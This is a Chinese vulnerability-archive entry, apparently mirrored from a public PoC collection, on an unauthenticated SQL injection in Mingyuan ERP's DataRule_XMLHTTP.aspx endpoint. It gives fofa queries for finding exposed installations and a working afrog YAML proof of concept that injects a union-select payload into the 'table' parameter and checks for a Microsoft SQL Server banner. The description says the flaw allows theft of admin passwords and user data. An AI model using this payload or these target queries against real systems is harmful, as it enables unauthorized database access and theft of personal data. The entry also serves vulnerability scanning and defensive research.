---
title: 'mingyuanyun-erp-datarule-xmlhttp-sqli: 明源ERP-DataRule_XMLHTTP-存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 明源云
product: mingyuanyun-erp-datarule-xmlhttp-sqli
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/mingyuanyun-erp-datarule-xmlhttp-sqli.yaml
biupoc_url: https://poc.biu.life/ti/JMLydLW0q5yU2tEAwOprPIBahDYWNDksXney8k8fRc2kQ9KSiK5EqdHRS447VG4EiOYOTCYbBzX3CxFRw8Mp-8fyiDlXqzNsOZVZWlKdAJLhUgzBCOBIB07mJxcJPDSW9SIs5tOKmKxP8bNrBCD8
references:
- https://www.cnblogs.com/0day-li/p/19007085
- https://www.wlaqsys.com/archives/12397
- https://www.ddpoc.com/DVB-2025-9685.html
- https://cn-sec.com/archives/4314636.html
- https://www.wlaqsys.com/archives/category/web1/%E6%98%8E%E6%BA%90%E5%9C%B0%E4%BA%A7erp
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
---

# mingyuanyun-erp-datarule-xmlhttp-sqli: 明源ERP-DataRule_XMLHTTP-存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JMLydLW0q5yU2tEAwOprPIBahDYWNDksXney8k8fRc2kQ9KSiK5EqdHRS447VG4EiOYOTCYbBzX3CxFRw8Mp-8fyiDlXqzNsOZVZWlKdAJLhUgzBCOBIB07mJxcJPDSW9SIs5tOKmKxP8bNrBCD8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：mingyuanyun-erp-datarule-xmlhttp-sqli
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

某源地产ERP系统 WebService服务针对客户端IP权限校验时,XMLHTTP接口出现SQL注入漏洞，未经身份验证的恶意攻击者利用 SQL 注入漏洞获取数据库中的信息(例如管理员后台密码、站点用户个人信息,之外，攻击者甚至可以在高权限下向服务器写入命令，进一步获取服务器系统权限。fofa: body="明源地产ERP" || body="用户登录-明源云ERP" || (body="明源云" && body="ERP") || body="/PubPlatform/Login/index.aspx"

## PoC

```yaml
id: mingyuanyun-erp-datarule-xmlhttp-sqli

info:
  name: 明源ERP-DataRule_XMLHTTP-存在SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    某源地产ERP系统 WebService服务针对客户端IP权限校验时,XMLHTTP接口出现SQL注入漏洞，未经身份验证的恶意攻击者利用 SQL 注入漏洞获取数据库中的信息(例如管理员后台密码、站点用户个人信息,之外，攻击者甚至可以在高权限下向服务器写入命令，进一步获取服务器系统权限。
    fofa: body="明源地产ERP" || body="用户登录-明源云ERP" || (body="明源云" && body="ERP") || body="/PubPlatform/Login/index.aspx"
  reference:
    - https://cn-sec.com/archives/3304116.html
  tags: mingyuanyun,erp,sqli
  created: 2025/08/25

set:
  hostname: request.url.host

rules:
  r0:
    request:
      method: GET
      path: /BUAdjust/DataRule/DataRule_XMLHTTP.aspx/?ywtype=getFieldXML&table=-1%27%20union%20select%20@@version--
    expression: >-
      response.status == 200 && response.body.bcontains(b"Microsoft SQL Server")

expression: r0()
```

独立文件：[`pocs/2025/2025_mingyuanyun-erp-datarule-xmlhttp-sqli-明源erp-datarule-xmlhttp-存在sql注入漏洞.yaml`](../../pocs/2025/2025_mingyuanyun-erp-datarule-xmlhttp-sqli-明源erp-datarule-xmlhttp-存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/mingyuanyun-erp-datarule-xmlhttp-sqli.yaml
- https://www.cnblogs.com/0day-li/p/19007085
- https://www.wlaqsys.com/archives/12397
- https://www.ddpoc.com/DVB-2025-9685.html
- https://cn-sec.com/archives/4314636.html
- https://www.wlaqsys.com/archives/category/web1/%E6%98%8E%E6%BA%90%E5%9C%B0%E4%BA%A7erp
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
